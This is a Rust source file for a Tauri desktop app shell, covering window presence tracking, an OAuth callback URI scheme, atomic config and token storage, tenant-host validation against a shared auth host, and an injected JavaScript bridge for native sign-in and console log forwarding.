mod autostart;
mod download_link;
mod installer;
// The background notification actions and the REST calls behind them exist on
// both desktop platforms; Linux has no notification backend at all, so neither
// module is built there.
#[cfg(any(target_os = "macos", target_os = "windows"))]
mod chat_api;
#[cfg(target_os = "macos")]
mod macos_un;
#[cfg(target_os = "macos")]
mod macos_wake;
mod nats;
#[cfg(any(target_os = "macos", target_os = "windows"))]
mod notification_actions;
mod notifications;
mod pending_link;
mod playbook_link;
mod tokens;
mod updater;
#[cfg(target_os = "windows")]
mod windows_activator;
// Also compiled for a macOS test run: the toast XML and the button-argument
// codec fail inside the notification platform rather than in a stack trace, so
// they are worth testing on the host the rest of CI already uses. Not on Linux,
// where `notification_actions` — which this depends on — does not exist.
#[cfg(any(target_os = "windows", all(target_os = "macos", test)))]
mod windows_toast;

use std::sync::{
    atomic::{AtomicUsize, Ordering},
    Mutex,
};

use serde::{Deserialize, Serialize};
use tauri::{
    image::Image,
    menu::{CheckMenuItem, Menu, MenuItem},
    tray::{MouseButton, MouseButtonState, TrayIconBuilder, TrayIconEvent},
    webview::{Color, NewWindowFeatures, NewWindowResponse, PageLoadEvent, PageLoadPayload},
    AppHandle, Emitter, Manager, State, WebviewUrl, WebviewWindow, WebviewWindowBuilder,
    WindowEvent,
};
use tokens::{NativeAuthTokens, PageTokens};

/// App background applied to every window so no white frame shows before the
/// page paints (matches the dark OpenFrame UI).
const WINDOW_BG: Color = Color(22, 22, 22, 255);

/// Title every window opens with, before its page has one.
/// [`mirror_document_title`] replaces it as soon as the page reports one.
/// A window must not fall back to its URL here: a child window's is a
/// `tauri://localhost/...` bundle URL, which is an internal detail and reads as
/// a broken window.
const WINDOW_TITLE: &str = "OpenFrame";

/// Floor for every window the app opens, main and child alike. The UI's
/// narrowest layout still assumes this much room, and without it a child window
/// can be dragged down to a few pixels. There is deliberately no ceiling —
/// neither window has one.
const MIN_WINDOW_WIDTH: f64 = 1024.0;
const MIN_WINDOW_HEIGHT: f64 = 700.0;

/// Cap on a title mirrored in from a page, in characters. Long enough for any
/// real title; short enough that a window's titlebar entry stays a label.
const MAX_WINDOW_TITLE_CHARS: usize = 200;

#[cfg(target_os = "macos")]
use tauri::ActivationPolicy;

pub(crate) const MAIN_LABEL: &str = "main";

/// The one URI scheme this app claims with the OS. Four hosts ride on it, and the
/// host is what tells them apart:
///
/// - `openframe-console://auth?devTicket=…` — the OAuth callback. The login runs
///   in the user's **default browser**, where their SSO session already is, so
///   the ticket cannot be read out of a webview we control; it has to be handed
///   back by the OS.
/// - `openframe-console://notify?payload=…` — what a Windows toast activates
///   (`notifications::CLICK_URI_PREFIX`).
/// - `openframe-console://download?id=…` - the download page's "Open the app"
///   link, carrying the id the installer was downloaded with (`download_link`).
/// - `openframe-console://ai/playbook?name=…` - opens Mingo with a chat command
///   written in its message box, never sent (`playbook_link`).
///
/// Registered on macOS by `Info.plist` (`CFBundleURLTypes`) and on Windows by
/// [`register_url_scheme`] (HKCU): one scheme, one registration, every use.
///
/// The frontend's sign-in hand-off page (`/auth/desktop-return/`) launches
/// `<scheme>://auth?…` with the login's outcome, naming the scheme as
/// `DESKTOP_APP_SCHEME` (`apps/web/src/lib/desktop-auth-return.ts`). Those two
/// must stay the same string — the page names the callback, the OS delivers it —
/// and a web test reads this constant to hold them together.
///
/// The SaaS gateway only honours a redirect that appears verbatim in
/// `openframe.gateway.redirect.allowed-uris`, so the hand-off page's exact URL
/// has to be in that list or the redirect is rewritten to the tenant root and the
/// browser keeps the ticket. `<scheme>://auth` stays listed for installed builds
/// whose bundled frontend still redirects straight to it. The OSS gateway
/// honours any requested redirect.
pub(crate) const URI_SCHEME: &str = "openframe-console";

/// Host that marks a URL on [`URI_SCHEME`] as the OAuth callback.
const AUTH_CALLBACK_HOST: &str = "auth";

/// How long a browser login may take before the parked `native_auth_start`
/// gives up. Generous on purpose: the person is in an SSO flow with a password
/// manager and possibly MFA, and unlike the old login window there is no close
/// event to cancel on — this timeout is the only thing that ends a login the
/// user walked away from.
const LOGIN_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(300);

// What a parked `native_auth_start` rejects with when it ends without an
// outcome. The frontend matches these by value (`MOBILE_AUTH_ERROR` and
// `DESKTOP_LOGIN_ERROR` in apps/web), and a web test reads them here.

/// The user's cancel, or a newer start replacing this one: the code the
/// frontend keeps quiet.
const USER_CANCELED_ERROR: &str = "USER_CANCELED";
/// No callback within [`LOGIN_TIMEOUT`].
const LOGIN_TIMEOUT_ERROR: &str = "LOGIN_TIMEOUT";
/// A callback that carried no outcome.
#[cfg(any(target_os = "macos", target_os = "windows"))]
const LOGIN_INCOMPLETE_ERROR: &str = "LOGIN_INCOMPLETE";

/// Baked-in shared auth host, set at compile time
/// (`OPENFRAME_SHARED_HOST_URL=https://… cargo build`). Overridable per install
/// by `shared_host` in config.json, which is how a dev build points at a stage
/// gateway without a rebuild.
const DEFAULT_SHARED_HOST: Option<&str> = option_env!("OPENFRAME_SHARED_HOST_URL");

/// PostHog project key and ingestion host, set at compile time like the shared host.
/// The page bundles a slim PostHog client that sends events only (no recorder,
/// surveys or remote scripts) and starts it only when both arrive in `window.__ENV`.
/// [`analytics_setting`] decides whether an install gets them.
const POSTHOG_KEY: Option<&str> = option_env!("OPENFRAME_POSTHOG_KEY");
const POSTHOG_HOST: Option<&str> = option_env!("OPENFRAME_POSTHOG_HOST");

static WINDOW_COUNTER: AtomicUsize = AtomicUsize::new(0);

/// Emitted to the main window each time it comes back in front of the user
/// after having been away — revealed from the tray, or unminimized — with how
/// long the absence lasted. The first reveal after launch announces nothing:
/// the page is loading its data anyway, and a resync would only race it.
///
/// Everything the UI keeps live resyncs off this, chiefly the Mingo chat tail,
/// which the user can talk to from a notification while the window is away.
///
/// Deliberately independent of the page's own `visibilitychange`, which
/// [`set_webview_visible`] separately tries to make trustworthy on Windows.
/// That mirroring rests on a reading of WebView2's visibility model; this event
/// rests on nothing but the window events the shell already handles, so a wrong
/// reading costs a redundant refetch rather than a frozen conversation. The two
/// are coalesced page-side.
///
/// Addressed to the main window only, and a page listener registered through
/// `tauriEventApi` (native-shell.ts) hears only events addressed to its own
/// window. For child windows to hear it too, emit to each window, as
/// `tokens::emit_token_update` does.
///
/// Consumed by `onNativeShellResumed` in the frontend's native-shell.ts.
const RESUME_EVENT: &str = "shell:resumed";

/// Whether the main window is in front of the user, since when it has not been,
/// and what the webview was last told. Guarded because window events arrive on
/// the event loop while `show_primary_window` can be called from a
/// notification's async task.
struct MainPresence {
    present: bool,
    /// Wall clock, not `Instant`. `Instant` is `CLOCK_UPTIME_RAW` on macOS and
    /// stops while the machine sleeps (`tokens::spawn_wake_watch` measures the
    /// gap: 398.7h of wall time against 140.2h monotonic on one machine), so a
    /// window that sat in the tray overnight would report only the minutes the
    /// machine was awake — and could fall under the page's threshold in exactly
    /// the case the event exists for. The page judges this against `Date.now()`,
    /// so the two have to be on the same clock.
    hidden_since: Option<std::time::SystemTime>,
    /// What the webview was last told, `None` until it has been told anything.
    /// Purely to avoid repeating the call: `Resized` arrives per frame of a
    /// drag, and a WebView2 visibility call is not something to spend per
    /// frame. It is not a correctness signal — `mirror_webview` re-reads
    /// `present` and converges on that.
    webview_visible: Option<bool>,
}

/// Presence is tracked as a state machine rather than read off each event
/// because the events are not edges: `Resized` fires for every pixel of a frame
/// drag, and neither a resume announced on each one nor a WebView2 visibility
/// call issued on each one is something the user should pay for.
static MAIN_PRESENCE: Mutex<MainPresence> = Mutex::new(MainPresence {
    present: false,
    hidden_since: None,
    webview_visible: None,
});

/// Serializes deciding the webview's visibility, making the call, and recording
/// what was decided — three steps that must not interleave with another
/// thread's, or a suppressed call pairs with an executed one.
///
/// Separate from [`MAIN_PRESENCE`] because the presence lock is taken from
/// window-event handlers that must not be blocked behind an OS call. Always
/// acquired FIRST, with `MAIN_PRESENCE` only in short spans inside it — one
/// ordering, so the two cannot deadlock.
static MIRROR: Mutex<()> = Mutex::new(());

/// macOS only: the dock icon tracks whether the APP has a window on screen, not
/// whether the main one does. Close-to-tray used to drop straight to Accessory,
/// which with a child window still open read as "the app quit" while its windows
/// sat there — and an Accessory app has no dock icon left to click to get back.
/// Call this whenever a window goes away, naming the one that is leaving:
/// `is_visible` is not reliably false yet for the window currently being closed.
#[cfg(target_os = "macos")]
fn sync_activation_policy(app: &AppHandle, leaving: &str) {
    let still_on_screen = app
        .webview_windows()
        .iter()
        .any(|(label, w)| label != leaving && w.is_visible().unwrap_or(false));
    let policy = if still_on_screen {
        ActivationPolicy::Regular
    } else {
        ActivationPolicy::Accessory
    };
    let _ = app.set_activation_policy(policy);
}

/// Record whether the main window is in front of the user, mirror that onto the
/// webview, and — on the way back — say how long it was away so the UI can
/// catch up on what it missed.
fn set_main_presence(app: &AppHandle, present: bool) {
    let away = {
        let mut presence = notifications::lock(&MAIN_PRESENCE);
        if presence.present == present {
            None
        } else {
            presence.present = present;
            if present {
                // A clock stepped backwards mid-absence yields Err; report
                // nothing rather than a nonsense duration — the page treats a
                // missing figure as "not a resume", which is the safe read.
                presence
                    .hidden_since
                    .take()
                    .and_then(|since| since.elapsed().ok())
            } else {
                presence.hidden_since = Some(std::time::SystemTime::now());
                None
            }
        }
    };

    mirror_webview(app);
    // `None` is either no transition at all or the first reveal after launch.
    let Some(away) = away else {
        return;
    };
    // The absence is reported rather than judged: the page applies its own
    // "long enough to have missed something" threshold, the same one it applies
    // to a browser tab.
    let payload = serde_json::json!({ "hiddenMs": away.as_millis() as u64 });
    if let Err(e) = app.emit_to(MAIN_LABEL, RESUME_EVENT, payload) {
        log::warn!("emit {RESUME_EVENT}: {e}");
    }
}

/// Forget the main window entirely — it is gone, and the one that replaces it
/// starts from nothing. Distinct from `set_main_presence(app, false)`, which
/// starts the hidden-since clock a destroyed window has no use for.
fn clear_main_presence() {
    let mut presence = notifications::lock(&MAIN_PRESENCE);
    presence.present = false;
    presence.hidden_since = None;
    presence.webview_visible = None;
}

/// Bring the webview's visibility into line with the presence recorded for the
/// window, whatever that has become by now.
///
/// Converges rather than applies each caller's own decision: two threads can
/// decide opposite things before either acts, and a caller acting on a stale
/// decision could suppress its `show` against a memo the other thread was about
/// to invalidate — leaving a blank window the memo believes is fine. Re-reading
/// the intent inside [`MIRROR`] makes the last decision the one that runs.
///
/// One gap remains, and it is not closed here: `Webview::show`/`hide` run inline
/// on the event-loop thread but are queued from any other, so a call issued
/// earlier from a background thread can still land later. Every hide comes from
/// a window event (inline), and only shows are ever issued off-thread, so the
/// reachable skew is a webview left VISIBLE behind a hidden window — the state
/// this mechanism is trying to improve on, not a regression from it, and the
/// next presence edge corrects it.
fn mirror_webview(app: &AppHandle) {
    let _serialized = notifications::lock(&MIRROR);
    let want = {
        let presence = notifications::lock(&MAIN_PRESENCE);
        if presence.webview_visible == Some(presence.present) {
            return;
        }
        presence.present
    };
    // Resolved inside the lock, not handed in: waiting for `MIRROR` can outlast
    // the window itself (sign-out destroys and rebuilds it), and telling a dead
    // window anything would still record the live one as told. A destroyed
    // window also leaves nothing to mirror — `clear_main_presence` forgets what
    // it was told, so the replacement is mirrored on its first reveal.
    let Some(window) = app.get_webview_window(MAIN_LABEL) else {
        return;
    };
    if set_webview_visible(&window, want) {
        notifications::lock(&MAIN_PRESENCE).webview_visible = Some(want);
    }
}

/// Tell the webview whether it is visible.
///
/// `Window::hide`/`show` move the OS window and stop there, which on Windows
/// leaves `CoreWebView2Controller.IsVisible` true and the page reporting itself
/// visible to nobody; Microsoft's guidance is that the host drives `IsVisible`
/// itself for exactly this reason. wry hides its own container child HWND, not
/// the top-level window, so this does not disturb the taskbar entry.
///
/// macOS is deliberately left alone: WKWebView already tracks its window's
/// occlusion, so `document.visibilityState` is correct there without help.
/// Reports whether the call went out, so a failure is not memoized as applied.
/// `Ok` means dispatched rather than applied — tauri-runtime-wry logs and
/// swallows the wry error on the event-loop side — so the only failure reaching
/// here is a dead event loop; leaving that unrecorded costs one redundant call
/// on the next presence edge and nothing else.
fn set_webview_visible(window: &WebviewWindow, visible: bool) -> bool {
    #[cfg(target_os = "windows")]
    {
        let webview: &tauri::Webview<_> = window.as_ref();
        let result = if visible {
            webview.show()
        } else {
            webview.hide()
        };
        if let Err(e) = result {
            log::warn!("set webview visible={visible}: {e}");
            return false;
        }
        true
    }
    #[cfg(not(target_os = "windows"))]
    {
        let _ = (window, visible);
        true
    }
}

/// The shell knows exactly one configured URL: the **shared auth host**. There
/// is no tenant host to configure — the bundle's /auth pages discover the
/// tenant from the user's email (`/sas/tenant/discover` on the shared host) and
/// the frontend pushes that tenant's origin down once login succeeds. Same model as
/// openframe-mobile, minus mobile's optional build-time single-tenant pin.
#[derive(Default, Serialize, Deserialize)]
#[serde(default)]
pub(crate) struct AppConfig {
    /// Shared auth host, e.g. "https://auth.openframe.example" — tenant discovery,
    /// /oauth/login, /oauth/dev-exchange and /oauth/refresh all live there.
    /// Empty/absent falls back to [`DEFAULT_SHARED_HOST`]. Read through
    /// [`shared_host`], never directly.
    shared_host: Option<String>,
    /// Tenant origin learned at login — the host discovery resolved, since the
    /// scheme callback carries none — pushed by the frontend via
    /// NativeAuth.setTenantHost. Shell-side networking (token refresh, NATS)
    /// uses it. Written by the shell, not by hand.
    pub(crate) learned_host: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) self_update_enabled: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) update_manifest_url: Option<String>,
    /// Managed-install policy for start-at-login: `Some` pins it in that
    /// direction and takes the toggle away from the user. Written by fleet
    /// tooling, never by the shell. Absent leaves the choice to the user.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) autostart_enforced: Option<bool>,
    /// Whether the start-at-login default has already been applied on this
    /// machine. Shell-written, and the reason the default is applied once
    /// rather than re-asserted at every launch over a user who turned it off.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) autostart_configured: Option<bool>,
    /// Set by an update that restarts while the user has a window open, so the
    /// process that comes back opens one even in a login session. Shell-written
    /// and cleared on the next launch.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) autostart_show_window_next_start: Option<bool>,
    /// Tray "Always Start Hidden": every cold start stays in the tray, not only
    /// the ones the login registration makes. Shell-written by the tray toggle;
    /// absent (or anything but `true`) leaves only a login start in the tray.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) start_hidden: Option<bool>,
}

/// The shared auth host in effect: config.json override, else the compile-time
/// default. `None` means the build was never given one — every auth call will
/// fail, so it is logged loudly at startup.
pub(crate) fn shared_host(cfg: &AppConfig) -> Option<String> {
    [cfg.shared_host.as_deref(), DEFAULT_SHARED_HOST]
        .into_iter()
        .flatten()
        .find(|s| !s.is_empty())
        .map(str::to_string)
}

/// The tenant origin login learned, if there is one. Everything the shell talks
/// to on the tenant — NATS, the chat API, refresh's fallback base — resolves it
/// through here rather than reading `learned_host` directly, so "unset" and
/// "empty string" cannot mean different things in different callers.
pub(crate) fn tenant_host(cfg: &AppConfig) -> Option<String> {
    cfg.learned_host
        .as_deref()
        .filter(|host| !host.is_empty())
        .map(str::to_string)
}

/// An analytics value this install may use: none unless it is on the shared host
/// the binary was built for. One release serves every environment, and an install
/// reaches stage or QA through `shared_host` in config.json, so the build cannot tell
/// them apart and their test traffic would land in production analytics.
fn analytics_setting<'a>(
    shared_host: Option<&str>,
    built_for: Option<&str>,
    value: Option<&'a str>,
) -> &'a str {
    let origin = |host: Option<&str>| {
        host.and_then(|host| url::Url::parse(host).ok())
            .map(|url| url.origin())
    };
    match (origin(shared_host), origin(built_for), value) {
        (Some(host), Some(built_for), Some(value)) if host == built_for => value,
        _ => "",
    }
}

/// RFC 3986 unreserved set. Anything the shell interpolates into a URL — an id
/// into a path, a value into a query — is escaped against this, so a value can
/// never smuggle in a path or a parameter of its own.
#[cfg(any(target_os = "windows", all(target_os = "macos", test)))]
pub(crate) const UNRESERVED: &percent_encoding::AsciiSet = &percent_encoding::NON_ALPHANUMERIC
    .remove(b'-')
    .remove(b'_')
    .remove(b'.')
    .remove(b'~');

fn config_path(app: &AppHandle) -> std::path::PathBuf {
    app.path()
        .app_config_dir()
        .expect("resolve app config dir")
        .join("config.json")
}

pub(crate) fn load_config(app: &AppHandle) -> AppConfig {
    std::fs::read_to_string(config_path(app))
        .ok()
        .and_then(|raw| serde_json::from_str(&raw).ok())
        .unwrap_or_default()
}

pub(crate) fn save_config(app: &AppHandle, cfg: &AppConfig) -> Result<(), String> {
    let data = serde_json::to_string_pretty(cfg).map_err(|e| e.to_string())?;
    write_atomic(&config_path(app), &data)
}

/// Write via a temp file + rename, so a concurrent reader never sees a
/// half-written file. `std::fs::write` truncates first, and both stores are
/// read from background tasks — a torn read of tokens.json deserializes as "no
/// session", which tears the notification subscription down.
///
/// Owner-only on unix, applied to the temp file so the target is never briefly
/// world-readable: tokens.json is plaintext here, unlike the mobile Keychain.
pub(crate) fn write_atomic(path: &std::path::Path, data: &str) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
    }
    let tmp = path.with_extension("tmp");
    std::fs::write(&tmp, data).map_err(|e| e.to_string())?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o600));
    }
    std::fs::rename(&tmp, path).map_err(|e| e.to_string())
}

/// Whether `path` sits on a read-only mount: on macOS, Gatekeeper's App
/// Translocation copy (a quarantined app opened where it was downloaded) or a
/// mounted disk image — places the app runs from but does not stay. `false`
/// when it cannot be told.
///
/// macOS only: elsewhere a read-only mount is not the app's home either way —
/// a Linux AppImage always runs from one, and its updater replaces the image
/// file instead.
#[cfg(target_os = "macos")]
pub(crate) fn on_read_only_mount(path: &std::path::Path) -> bool {
    use std::os::unix::ffi::OsStrExt;
    let Ok(path) = std::ffi::CString::new(path.as_os_str().as_bytes()) else {
        return false;
    };
    let mut fs = std::mem::MaybeUninit::<libc::statfs>::uninit();
    // SAFETY: `path` is NUL-terminated, and `fs` is read only after statfs
    // reported filling it.
    if unsafe { libc::statfs(path.as_ptr(), fs.as_mut_ptr()) } != 0 {
        return false;
    }
    let flags = unsafe { fs.assume_init() }.f_flags;
    flags & libc::MNT_RDONLY as u32 != 0
}

#[cfg(not(target_os = "macos"))]
pub(crate) fn on_read_only_mount(_path: &std::path::Path) -> bool {
    false
}

/// The same two names as `withLocalMode` in apps/web and the loopback sources in `devCsp`.
pub(crate) fn is_loopback_host(host: &str) -> bool {
    matches!(host, "localhost" | "127.0.0.1")
}

/// The URL parser accepts far more in a host than a tenant's name holds (`'`, `;`, `$`,
/// `(`, `{`), and the agent's install command is written from this one, so each label
/// is held to what may sit unquoted on that command line.
fn is_tenant_host_name(host: &str) -> bool {
    host.split('.').all(installer::is_install_arg)
}

/// Accept "acme.openframe.ai", "https://acme.openframe.ai", or "…/" and return
/// the origin, if it is a tenant of the shared host this app was built for.
///
/// Everything the shell does on the tenant goes to this origin: it dials NATS with
/// the bearer in a header, fetches the updater manifest from it, and downloads the
/// agent it runs as root from it. The page supplies the value, so it has to name a
/// host the backend could have issued. Tenants live on `<slug>.<zone>`, where the
/// zone is the shared host itself (`openframe.tenancy.base-domain` and the
/// gateway's `Host=*.` route are both `SHARED_HOST_URL`) less the `auth.` alias it
/// is also served under. Plain http is for a gateway on the developer's own box,
/// and only when the shared host is on it too.
pub(crate) fn tenant_origin(input: &str, shared_host: Option<&str>) -> Result<String, String> {
    let trimmed = input.trim();
    if trimmed.is_empty() {
        return Err("Host is empty".into());
    }
    let with_scheme = if trimmed.starts_with("http://") || trimmed.starts_with("https://") {
        trimmed.to_string()
    } else {
        format!("https://{trimmed}")
    };
    let url = url::Url::parse(&with_scheme).map_err(|e| format!("Invalid URL: {e}"))?;
    if !url.username().is_empty()
        || url.password().is_some()
        || url.path() != "/"
        || url.query().is_some()
        || url.fragment().is_some()
    {
        return Err("Tenant host must be a bare origin".into());
    }
    let shared = shared_host
        .and_then(|shared| url::Url::parse(shared).ok())
        .ok_or("No shared host to check the tenant host against")?;
    let shared_name = shared.host_str().unwrap_or_default();
    let host = url.host_str().unwrap_or_default();
    if !is_loopback_host(shared_name) && !is_tenant_host_name(host) {
        return Err(format!("Tenant host {host} is not a plain host name"));
    }
    let allowed = if is_loopback_host(shared_name) {
        is_loopback_host(host)
    } else {
        let zone = shared_name.strip_prefix("auth.").unwrap_or(shared_name);
        url.scheme() == "https"
            && (host == zone
                || host
                    .strip_suffix(zone)
                    .is_some_and(|sub| sub.ends_with('.')))
    };
    if !allowed {
        return Err(format!("Tenant host {host} is not under {shared_name}"));
    }
    Ok(url.origin().ascii_serialization())
}

/// `path` on the shared host's origin, where every ticket a sign-in gets is spent:
/// redeemed for a session, or used to read and finish a signup. Built here and
/// never taken from the page, so a ticket goes nowhere else.
fn shared_endpoint(shared_host: Option<&str>, path: &str) -> Result<url::Url, String> {
    let origin = shared_host
        .and_then(|shared| url::Url::parse(shared).ok())
        .map(|shared| shared.origin().ascii_serialization())
        .ok_or("No shared host configured")?;
    url::Url::parse(&format!("{origin}{path}")).map_err(|e| format!("Invalid shared host: {e}"))
}

/// JS injected into every window that hosts the bundled frontend, before any
/// page script runs. It supplies what the SSR server provides on the web:
/// (1) `window.__ENV` — the runtime env next-runtime-env reads (the export
///     build omits `<PublicEnvScript />`). `NEXT_PUBLIC_TENANT_HOST_URL` is
///     deliberately absent so `runtimeEnv.tenantHostUrl()` falls through to the
///     host login learned (`getStoredTenantHost`), which is what lets one binary
///     serve any tenant. No scheme is injected: the frontend names this app's
///     scheme itself (`DESKTOP_APP_SCHEME`, pinned to [`URI_SCHEME`] by a web
///     test).
/// (2) `window.__OPENFRAME_SHELL__.nativeAuth` — the login + token-custody
///     bridge, backed here by the native_auth_* Tauri commands. Load-bearing:
///     drop it and the frontend's `nativeAuthPlugin()` is null, which kills
///     desktop sign-in.
///
///   This used to be injected as a fake `window.Capacitor` with an
///   `isNativePlatform()` returning true, so the frontend's one "is this
///   native?" check covered desktop too. That impersonation is gone: the
///   frontend detects us from Tauri's own IPC globals (`lib/platform.ts`) and
///   reads this namespace for the bridge. Nothing here claims to be mobile, so
///   phone-only features (FCM push, biometrics, safe-area insets, Android
///   back) cannot switch on by accident. Method names still match
///   openframe-mobile's NativeAuthPlugin — one frontend interface, two
///   implementations — but only the methods desktop actually implements.
fn env_init_script(app: &AppHandle) -> String {
    let shared = shared_host(&load_config(app));
    let env = serde_json::json!({
        "NEXT_PUBLIC_SHARED_HOST_URL": shared.as_deref().unwrap_or_default(),
        "NEXT_PUBLIC_APP_MODE": "saas-tenant",
        "NEXT_PUBLIC_POSTHOG_KEY":
            analytics_setting(shared.as_deref(), DEFAULT_SHARED_HOST, POSTHOG_KEY),
        "NEXT_PUBLIC_POSTHOG_HOST":
            analytics_setting(shared.as_deref(), DEFAULT_SHARED_HOST, POSTHOG_HOST),
    });
    format!(
        r#"window.__ENV = {env};
window.__OPENFRAME_SHELL__ = {{
  nativeAuth: {{
    start: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_start', {{
        url: o.url, callbackScheme: o.callbackScheme
      }});
    }},
    cancel: function () {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_cancel');
    }},
    pendingSignup: function () {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_pending_signup');
    }},
    completeSignup: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_complete_signup', {{
        tenantName: o.tenantName, tenantDomain: o.tenantDomain, attribution: o.attribution || null
      }});
    }},
    revokeSession: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_revoke_session', {{
        tenantId: (o && o.tenantId) || null
      }});
    }},
    getTokens: function () {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_get_tokens');
    }},
    setTokens: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_set_tokens', {{
        accessToken: (o && o.accessToken) || null
      }});
    }},
    clearTokens: function () {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_clear_tokens');
    }},
    refreshTokens: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_refresh_tokens', {{
        rejectedAccessToken: (o && o.rejectedAccessToken) || null
      }});
    }},
    setTenantHost: function (o) {{
      return window.__TAURI_INTERNALS__.invoke('native_auth_set_tenant_host', {{ origin: o.origin }});
    }}
  }}
}};
(function () {{
  var forward = function (level, message) {{
    try {{
      window.__TAURI_INTERNALS__.invoke('webview_log', {{ level: level, message: String(message).slice(0, 2000) }});
    }} catch (e) {{}}
  }};
  window.addEventListener('error', function (e) {{
    forward('error', e.message + ' @ ' + e.filename + ':' + e.lineno);
  }});
  window.addEventListener('unhandledrejection', function (e) {{
    var r = e.reason;
    forward('error', 'unhandledrejection: ' + ((r && (r.stack || r.message)) || r));
  }});
  var origError = console.error.bind(console);
  console.error = function () {{
    var parts = Array.prototype.slice.call(arguments).map(function (a) {{
      if (typeof a === 'string') return a;
      try {{ return JSON.stringify(a); }} catch (_) {{ return String(a); }}
    }});
    forward('error', parts.join(' '));
    origError.apply(null, arguments);
  }};
  forward('info', 'bundle booting; origin=' + location.origin + ' __ENV=' + JSON.stringify(window.__ENV));
}})();"#
    )
}

/// Webview console/error forwarding into the shell log. Release builds ship
/// without devtools, so without this the bundle's runtime errors are invisible
/// (the mobile shell gets Safari Web Inspector instead). Wired by env_init_script.
#[tauri::command]
fn webview_log(window: WebviewWindow, level: String, message: String) {
    let label = window.label().to_string();
    match level.as_str() {
        "error" => log::error!("[webview:{label}] {message}"),
        "warn" => log::warn!("[webview:{label}] {message}"),
        _ => log::info!("[webview:{label}] {message}"),
    }
}

/// Mirror the page's title onto the native window title, the way a browser
/// titles a tab. Wired with `on_document_title_changed`, so the *webview*
/// reports its own title (KVO on WKWebView, equivalents on WebView2/WebKitGTK)
/// and it lands on the window that actually changed.
///
/// Deliberately NOT injected script calling a command: a child window has to be
/// built with the opener's webview configuration — macOS requires that for
/// `window.open` to work at all (`NewWindowResponse::Create`) — and that
/// configuration carries the user-content controller that hosts Tauri's IPC
/// handler. A child's `invoke` therefore arrives under the OPENER's identity, so
/// a script-driven sync left every child stuck on its opening title and retitled
/// the MAIN window whenever a child navigated.
fn mirror_document_title(window: WebviewWindow, title: String) {
    let title: String = title.trim().chars().take(MAX_WINDOW_TITLE_CHARS).collect();
    // A document with no title of its own must not blank the window's; it keeps
    // whatever it opened with.
    if title.is_empty() {
        return;
    }
    if let Err(e) = window.set_title(&title) {
        log::warn!(
            "[webview:{}] could not set window title: {e}",
            window.label()
        );
    }
}

fn open_main_window(app: &AppHandle) -> Result<(), String> {
    if app.get_webview_window(MAIN_LABEL).is_some() {
        show_primary_window(app);
        return Ok(());
    }
    // Close-to-tray drops the app to Accessory; a window created after that
    // (sign-out recreates one) would otherwise come back with no dock icon.
    #[cfg(target_os = "macos")]
    let _ = app.set_activation_policy(ActivationPolicy::Regular);

    let handler_app = app.clone();
    let window = WebviewWindowBuilder::new(app, MAIN_LABEL, WebviewUrl::App("index.html".into()))
        .initialization_script(env_init_script(app))
        .title(WINDOW_TITLE)
        .on_document_title_changed(mirror_document_title)
        .inner_size(1280.0, 860.0)
        .min_inner_size(MIN_WINDOW_WIDTH, MIN_WINDOW_HEIGHT)
        .resizable(true)
        .background_color(WINDOW_BG)
        .visible(false)
        .on_new_window(move |url, features| handle_new_window(&handler_app, url, features))
        .on_page_load(handle_page_load)
        // Tauri's file-drop handler swallows every drag session at the
        // NSDraggingDestination / WebView2 layer, so the page never sees
        // dragover/drop and HTML5 drag-and-drop (the ticket board) is dead.
        // Nothing here consumes file drops, so opt out of the handler.
        .disable_drag_drop_handler()
        .build()
        .map_err(|e| e.to_string())?;
    spawn_show_fallback(&window);
    Ok(())
}

/// Recreate the main window after destroy(). The destroy is processed by the
/// event loop after the calling command returns, so the label can still be
/// taken here — and sync commands run on the main thread, so waiting inline
/// would deadlock the event loop. Poll from a spawned task instead.
fn reopen_main_window(app: &AppHandle) {
    let app = app.clone();
    tauri::async_runtime::spawn(async move {
        for _ in 0..50 {
            if app.get_webview_window(MAIN_LABEL).is_none() {
                raise_or_open_main_window(&app);
                return;
            }
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
        // Either the destroyed window never released the label, or something
        // else (the tray, a notification) already rebuilt it — both leave the
        // label taken, and only the first is a problem.
        log::warn!("reopen main window: label still taken after destroy");
    });
}

/// Reveal the window once its page has painted, so the user never sees the
/// webview's default white background flash before the dark UI renders. Also
/// closes the notification click gate again for each new document: the
/// webview's `notification:click` listener does not survive a page load.
fn handle_page_load(window: WebviewWindow, payload: PageLoadPayload<'_>) {
    match payload.event() {
        PageLoadEvent::Started if window.label() == MAIN_LABEL => {
            notifications::reset_click_gate(window.app_handle());
        }
        PageLoadEvent::Finished => {
            let _ = window.show();
            let _ = window.set_focus();
            if window.label() == MAIN_LABEL {
                set_main_presence(window.app_handle(), true);
            }
        }
        _ => {}
    }
}

/// Safety net: reveal the window even if the page load stalls or never fires the
/// finished event, so it can't stay invisible forever. show() is idempotent.
fn spawn_show_fallback(window: &WebviewWindow) {
    let window = window.clone();
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_millis(2500));
        let _ = window.show();
        if window.label() == MAIN_LABEL {
            set_main_presence(window.app_handle(), true);
        }
    });
}

/// Schemes of the other apps a page may hand a link to; the OS opens
/// whichever app claims the scheme. Nothing else outside http(s) leaves the app.
///
/// - `mailto` — an email address in a chat answer.
/// - `openframe-chat` — Fae, the end-user chat the agent installs on the device.
///   "Open Fae" in the Getting Started tour opens `openframe-chat://open`.
